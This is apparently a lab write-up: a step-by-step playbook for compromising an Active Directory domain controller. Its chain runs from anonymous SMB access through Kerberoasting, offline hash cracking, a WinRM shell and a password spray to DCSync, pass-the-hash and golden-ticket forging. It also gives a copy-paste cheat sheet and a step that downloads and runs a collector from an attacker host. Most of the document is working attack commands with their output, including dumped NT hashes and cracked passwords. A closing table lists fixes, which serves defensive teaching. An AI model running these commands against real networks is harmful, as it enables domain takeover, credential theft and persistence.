# Black-Box AD Playbook — `10.0.16.216` / `DRY.MARTINI.BARS`

> One IP, no creds, no info. Each step: **what the tool is → what the flags do → why now → how to read it**.
> Target: `DC01`, Windows Server 2025 build 26100, domain `DRY.MARTINI.BARS`.

**The loop:** `PROBE → IDENTIFY SERVICE → TRY its obvious misconfig → GET ARTIFACT (share / cred / hash / session) → REPEAT`

**The chain:** anon share → plaintext cred → kerberoast → offline crack → WinRM shell → spray reuse → Domain Admin → DCSync → all NTDS hashes.

## Toolbox

| Tool | What it is | Used for |
|---|---|---|
| `nmap` | Port scanner + service fingerprint + NSE scripts | What's listening, OS/domain |
| `smbclient` | Samba's SMB client (file sharing over 445) | List/read shares |
| `nxc` (NetExec) | Multi-protocol toolkit (`smb`, `ldap`, `winrm`, `rdp`, `mssql`) | Validate creds, spray, exec |
| `impacket-*` | Python Windows/AD protocol library | lookupsid, GetUserSPNs, secretsdump, ticketer |
| `hashcat` | Offline cracker | Crack TGS / AS-REP / NetNTLMv2 |
| `evil-winrm` | WinRM interactive shell | Shell + `upload`/`download` |
| `SharpHound.exe` | BloodHound C# collector, runs in-domain | Map attack paths |
| BloodHound CE 9.10.1 | Graph analysis UI (`/ui/explore`) | Read and verify paths |

---

## 1. Recon — what is this IP?

**Why now:** you can't pick an attack until you know OS, services and domain. nmap gives all three with no creds; every later choice comes from its output.

```bash
nmap -sC -sV 10.0.16.216 -oN nmap.txt
```
- `-sC` — default NSE scripts (SMB/LDAP scripts leak the AD domain name).
- `-sV` — banner/version detection.
- `-oN` — save normal output; never rescan what you already have.

Optional sweep: `nmap -p- --min-rate 5000 -T4 10.0.16.216`
- `-p-` all 65,535 TCP ports; `-T4` aggressive timing; `--min-rate` packets/sec.
- **Gotcha (this lab):** under load the host rate-limits and reports open ports (88/389/5985) as *filtered*. Use the sweep for discovery, `-sC -sV` for truth, and slow down (`-Pn`, lower rate) if ports vanish.

**Reading the output:**
```
53, 88, 135, 139, 389, 445, 464, 593, 636, 3268, 3269 → Domain Controller
Domain: DRY.MARTINI.BARS   Host: DC01   Server 2025 build 26100
3389/tcp RDP   ·  5985/tcp WinRM (remote exec door)  → remote management surface
smb2-security-mode: signing enabled but not required  → relay surface
RDP cert CN = DC01.DRY.MARTINI.BARS  → hostname without LDAP
```

**Decision:** 445 is open and there's no custom web app → try SMB with no credentials.

## 2. Anonymous SMB — the `notes` share

**Why now:** before you have a username, spraying and roasting are impossible. Anonymous SMB needs nothing, risks no lockout, and non-standard shares are where humans dump notes and credentials.

```bash
smbclient -L //10.0.16.216/ -N
```
- `-L //host/` — list shares; `-N` — no password (null session, skips prompt).

```bash
smbclient //10.0.16.216/notes -N     # ls ; get notes.txt
```
- `//host/share` — connect to that share anonymously; `get <file>` downloads to your cwd.
- Non-interactive: `printf 'ls\nget notes.txt\nquit\n' | smbclient //10.0.16.216/notes -N`

**Reading it:** `ADMIN$ C$ IPC$ NETLOGON SYSVOL` are standard DC shares. `notes` is not — test it. `notes.txt` ends with:
```
creds
mprice:*martini*
```
That's a plaintext `username:password` — the first artifact.

*Alternatives if empty:* `enum4linux-ng -A 10.0.16.216`, `nxc smb 10.0.16.216 -u '' -p '' --shares`.

## 3. Validate the leaked credential

**Why now:** a note can be stale or a decoy, and a bad cred poisons everything built on it. SMB is the baseline domain-auth check — works for **any** domain user, unlike WinRM which needs group membership.

```bash
nxc smb 10.0.16.216 -u mprice -p '*martini*'
```
- `smb` — NTLM logon over 445; `-u`/`-p` the pair.
- **Quote passwords containing `*`** — otherwise the shell glob-expands them and you test the wrong string.

**Reading it:**
```
[+] DRY.MARTINI.BARS\mprice:*martini*   → valid domain user
(signing:False)                          → relay surface
no (Pwn3d!)                              → not local admin
```

**Decision:** valid, unprivileged → use it to enumerate.

## 4. Enumerate users and groups

**Why now:** roasting needs usernames to aim at. The note gave one; enumeration reveals accounts you'd never guess, especially service accounts.

```bash
impacket-lookupsid 'mprice:*martini*@10.0.16.216'
```
- Impacket target form is `domain/user:password@host` (domain inferred from the DC here).
- Talks MS-LSARPC over `\pipe\lsarpc` and walks RIDs (`500`, `501`, …), asking the DC to resolve each to a name — no base-DN guessing, no LDAP rights needed.

**Reading it:**
```
Domain SID: S-1-5-21-3716536509-2861296316-2740169710
1104: DRY\mprice       (SidTypeUser)
1105: DRY\athena.t0    (SidTypeUser)
1106: DRY\ATHENA_SVC   (SidTypeUser)
```
Every `SidTypeUser` is a target. `ATHENA_SVC` looks like a service account → likely has an SPN.

*Alternatives:* `rpcclient -U 'DRY.MARTINI.BARS/mprice%*martini*' 10.0.16.216 -c 'enumdomusers'`, `nxc ldap 10.0.16.216 -u mprice -p '*martini*' --users --groups`.

## 5. Kerberoasting

**Why now:** any account with an SPN gets a TGS encrypted with its password key. Any domain user can request it, take it offline and crack it — no lockout, no failed-login noise. Service accounts tend to have weak passwords.

**Why not spray here:** spraying can lock accounts and is loud; only spray after checking the policy, and only when roasting fails.

```bash
impacket-GetUserSPNs 'DRY.MARTINI.BARS/mprice:*martini*' -dc-ip 10.0.16.216 -request -outputfile tgs.txt
```
- `-request` — fetch the ticket; without it you only list accounts.
- `-dc-ip` pin the DC; `-outputfile` saves the `$krb5tgs$` line.
- `-aes` only if the account is AES-only (RC4 cracks much faster).

**Reading it:**
```
SPN: HTTP/athena.dry.martini.bar   Name: ATHENA_SVC
MemberOf: CN=Remote Management Users,CN=Builtin,...
LastLogon: <never>
```
Two facts decide the rest: `ATHENA_SVC` is **kerberoastable**, and it is in **Remote Management Users** — cracking it means WinRM, i.e. a shell.

Hash header `$krb5tgs$23$...` → etype 23 = RC4 → hashcat mode `13100`.

*If an account had `DONT_REQ_PREAUTH` instead:* AS-REP roast with `impacket-GetNPUsers ... -request` → `$krb5asrep$23$`.

## 6. Crack offline

**Why offline:** no lockout, no DC logging, millions of guesses safely. Never brute online what you can crack offline.

```bash
hashcat -m 13100 -a 0 tgs.txt /usr/share/wordlists/rockyou.txt
hashcat -m 13100 tgs.txt --show
```
- `-m 13100` Kerberos TGS-REP etype 23; `-a 0` straight dictionary (`-a 3` mask, `-a 6/7` hybrid).
- Order matters: hash file then wordlist. `--show` reads the potfile.
- `rockyou.txt` = 14.3M leaked passwords at `/usr/share/wordlists/rockyou.txt`.

**Result:** `ATHENA_SVC : 1dirtymartini` (100%).

Mode sheet: `13100` TGS-RC4 · `18200` AS-REP-RC4 · `7500` preauth · `5600` NetNTLMv2.

## 7. WinRM shell

**Why WinRM:** the roast output already showed `Remote Management Users`, and nmap showed `5985` open — door matches artifact. RDP is open too, but that group doesn't grant it.

```bash
nxc winrm 10.0.16.216 -u athena_svc -p '1dirtymartini'
nxc winrm 10.0.16.216 -u athena_svc -p '1dirtymartini' --shell-type powershell -x 'whoami; hostname'
evil-winrm -i 10.0.16.216 -u athena_svc -p '1dirtymartini'
```
- `winrm` speaks WS-Management on 5985 (`-S` for 5986/TLS). `(Pwn3d!)` = remote execution rights.
- `--shell-type powershell` picks a PowerShell endpoint; `-x '<cmd>'` runs one command.
- `evil-winrm` gives the interactive shell plus `upload`, `download`, `Invoke-Binary`; `-H <hash>` for pass-the-hash.

**Gotchas from this lab:**
- default `cmd` shell failed: `... has no 'Invoke' rights to execute command (shell type: cmd)` — use `--shell-type powershell`.
- `evil-winrm` exited silently (rc=1) once — verify with `nxc winrm` first, use evil-winrm for the interactive session.
- fallbacks: `impacket-wmiexec/psexec/smbexec`, `nxc smb -X` if SMB admin.

**Verify, don't assume** — a shell is not privilege:
```powershell
whoami ; hostname ; whoami /groups
→ dry\athena_svc @ DC01
```
`athena_svc` has WinRM rights but no local admin on DC01, so it cannot DCSync (step 10).

## 8. Map the domain — SharpHound → BloodHound

**Why now:** you have domain creds and code exec *inside* the domain. SharpHound sees sessions, logged-on users, local admins and ACLs an external collector misses.

```bash
# attacker host
cd /usr/share/sharphound && python3 -m http.server 8000
```
```powershell
# WinRM session
Invoke-WebRequest -Uri http://10.200.147.153:8000/SharpHound.exe -OutFile .\SharpHound.exe
.\SharpHound.exe -c All
download 20261220232211_BloodHound.zip
```
- `-c All` — every collector; `-c DCOnly` = LDAP only, quiet, touches no hosts.
- `-d DRY.MARTINI.BARS` target domain; `--ZipFileName` output name; `-t` threads.
- `download` is evil-winrm's built-in pull. Upload the zip to BloodHound CE via **Quick Upload**.
- Run as the domain user, not SYSTEM: session data depends on who you are.

**Result:** 313 objects, ~12 s, one zip.

### Reading the two graphs

**Graph A — `athe_svc_to_domainadmin.png`**

<img width="1477" height="252" alt="athe_svc_to_domainadmin" src="https://github.com/user-attachments/assets/a353fa2d-4ce6-4aff-b41b-6ebf29941579" />

```
ATHENA_SVC --CanPSRemote--> DC01 --DCSync--> DRY.MARTINI.BARS --Contains--> USERS --Contains--> DOMAIN ADMINS
```

- `CanPSRemote` — the WinRM shell you already have.
- `DCSync` belongs to **DC01**, not `athena_svc`; every DC has it. Not inherited.
- `Contains` is directory structure, not an attack; `Domain Admins` lives under `CN=Users`.
- Honest reading: `athena_svc` has code exec on a DC as a normal user — one hop from Domain Admin if local escalation is possible.

**Graph B — `athe_to_to_domainadmin.png`**

<img width="1028" height="291" alt="athe_to_to_domainadmin" src="https://github.com/user-attachments/assets/092857ad-ceb2-4c0d-b5e3-d96ab085e093" />

```
ATHENA.T0 --MemberOf--> DOMAIN ADMINS
```

`athena.t0` is a **direct Domain Admin** → the pivot target for the reuse test in step 9. (Name is `.t0` with a zero; truncated labels look like `.TO`.)

**Reproducing in CE 9.10.1:** Explore → `PATHFINDING` tab (`P`) → set Start/Destination → run. Legacy's right-click "Shortest Paths" is gone; prebuilt queries live under `CYPHER` → **Saved Queries** (collapsed by default).

## 9. Spray the password you already have

**Why now:** one cracked password is a reuse test, and you have the username list. Graph B already told you the prize.

```bash
nxc ldap 10.0.16.216 --pass-pol                       # ALWAYS first
nxc smb 10.0.16.216 -u users.txt -p '1dirtymartini' --continue-on-success -t 1
```
- `-u users.txt` one user per line; `--continue-on-success` keeps going after a hit.
- **Gotcha:** `Connection Error: The NETBIOS connection with the remote host timed out` is the DC throttling parallel logons, not a bad password. Re-run with `-t 1`; earlier hits are valid.

**Result:**
```
[+] DRY.MARTINI.BARS\athena.t0:1dirtymartini (Pwn3d!)
[+] DRY.MARTINI.BARS\ATHENA_SVC:1dirtymartini
```
`Pwn3d!` on SMB = local admin on DC01 — and local admin on a DC *is* Domain Admin.

## 10. DCSync — dump the domain

**Why `athena.t0` and not `athena_svc`:** DCSync needs `Replicating Directory Changes`, held only by Domain Admins and DCs. `athena_svc` logs on to the DC but gets `ERROR_DS_DRA_ACCESS_DENIED`. Confirm rights with one account before pulling the database.

```bash
impacket-secretsdump 'DRY.MARTINI.BARS/athena.t0:1dirtymartini'@10.0.16.216 -dc-ip 10.0.16.216 -just-dc-user Administrator
impacket-secretsdump 'DRY.MARTINI.BARS/athena.t0:1dirtymartini'@10.0.16.216 -dc-ip 10.0.16.216 -just-dc-ntlm -outputfile ntds_dump
```
- `-just-dc-user <name>` one account, fast rights check.
- `-just-dc-ntlm` NTDS only, skip Kerberos keys (`-just-dc` keeps them).
- `-dc-ip` pin the DC; `-outputfile` writes `ntds_dump.ntds`.
- Offline alternative: `-sam -security -system -ntds ... -use-vss`.
- `secretsdump.py` and `impacket-secretsdump` are the same tool.

**Result:**
```
Administrator:500:...:d5cad8a9782b2879bf316f56936f1e36:::
krbtgt:502:...:22ebc290e67668629c8d0812662a9c51:::
mprice:1104:...:821e97e217ddc6e433ac92e0b92955fc:::
athena.t0:1105:...:5f4ae3ddff03f730dd0f1ab97f5849eb:::
ATHENA_SVC:1106:...:5f4ae3ddff03f730dd0f1ab97f5849eb:::
DC01$:1000:...:c044d8823c6f360fba86757c85cc2a99:::
```
`athena.t0` and `ATHENA_SVC` share the same NT hash — same password, which is why the spray worked.

## 11. Use the hashes

```bash
nxc smb 10.0.16.216 -u Administrator -H d5cad8a9782b2879bf316f56936f1e36
nxc winrm 10.0.16.216 -u Administrator -H d5cad8a9782b2879bf316f56936f1e36

impacket-ticketer -nthash 22ebc290e67668629c8d0812662a9c51 \
  -domain-sid S-1-5-21-3716536509-2861296316-2740169710 \
  -domain DRY.MARTINI.BARS Administrator
export KRB5CCNAME=Administrator.ccache
impacket-psexec -k -no-pass DC01.DRY.MARTINI.BARS
```
- `-H` pass-the-hash, no cracking needed; the NT hash *is* the NTLM credential.
- `krbtgt` hash forges a ticket for any principal (golden ticket) = persistence; domain SID came from `lookupsid`.
- After this, everything is persistence or cleanup.

---

## Root causes & fixes

| Misconfiguration | Where | Fix |
|---|---|---|
| Anonymous SMB read on a custom share | `\\DC01\notes` | Disable null sessions, ACL shares, never store plaintext creds |
| Kerberoastable service account with weak password | `ATHENA_SVC` (`HTTP/...`) | 25+ char random password for SPN accounts, gMSA |
| Password reuse across accounts | `athena_svc` = `athena.t0` | Unique passwords, ban breached lists |
| Domain Admin used as a service identity | `athena.t0` in `Domain Admins` | Tier the account, no DA for service work |
| SMB signing not required | `signing:False` | Enforce SMB signing (kills NTLM relay) |
| WinRM reachable network-wide | `5985/tcp` | Segment management plane, JEA, host firewall |

## Branching when a step fails

| Dead end | Next attempt | Why |
|---|---|---|
| No null SMB shares | `enum4linux-ng`, `ldapsearch -x -H ldap://10.0.16.216 -s base` | LDAP naming context is often unauthenticated |
| No usernames | `kerbrute userenum -d DRY.MARTINI.BARS --dc 10.0.16.216 users.txt` | Kerberos answers differently for valid users, no lockout |
| Usernames, no creds | `nxc ldap 10.0.16.216 --pass-pol`, then spray `--continue-on-success -t 1` | Threshold first, or you lock the domain |
| Creds, no roast hits | AS-REP roast, SYSVOL GPP passwords, LDAP descriptions | Different misconfig → different crackable hash |
| Spray returns NETBIOS timeouts | Re-run `-t 1` | DC throttles parallel logons; not a credential failure |
| DCSync `DRA_ACCESS_DENIED` | Not DA/DC — spray for one or get local admin on a DC | Replication rights aren't granted by WinRM access |
| No WinRM | `nxc rdp`, `impacket-wmiexec/psexec/smbexec`, MSSQL:1433 | Match the service actually open |
| Signing not required | Responder / ntlmrelayx + coercion | Relay only works without signing |
| SharpHound blocked | `bloodhound-python -c All`, or `-c DCOnly` | Different collector; LDAP-only avoids host touching |
| Kerberos auth errors | `USER@DOMAIN`, sync clock | 5-min skew kills Kerberos |

## Cheat sheet

```bash
# recon
nmap -sC -sV 10.0.16.216 -oN nmap.txt

# anonymous SMB
smbclient -L //10.0.16.216/ -N
smbclient //10.0.16.216/notes -N                  # ls ; get notes.txt

# cred handling
nxc smb 10.0.16.216 -u mprice -p '*martini*'
impacket-lookupsid 'mprice:*martini*@10.0.16.216'
impacket-GetUserSPNs 'DRY.MARTINI.BARS/mprice:*martini*' -dc-ip 10.0.16.216 -request -outputfile tgs.txt
hashcat -m 13100 -a 0 tgs.txt /usr/share/wordlists/rockyou.txt

# shell
nxc winrm 10.0.16.216 -u athena_svc -p '1dirtymartini' --shell-type powershell -x 'whoami; hostname'
evil-winrm -i 10.0.16.216 -u athena_svc -p '1dirtymartini'

# post-shell
cd /usr/share/sharphound && python3 -m http.server 8000
#   PS> iwr http://10.200.147.153:8000/SharpHound.exe -OutFile .\SharpHound.exe ; .\SharpHound.exe -c All
nxc ldap 10.0.16.216 --pass-pol
nxc smb 10.0.16.216 -u users.txt -p '1dirtymartini' --continue-on-success -t 1
impacket-secretsdump 'DRY.MARTINI.BARS/athena.t0:1dirtymartini'@10.0.16.216 -just-dc-ntlm -outputfile ntds_dump
nxc smb 10.0.16.216 -u Administrator -H d5cad8a9782b2879bf316f56936f1e36
```
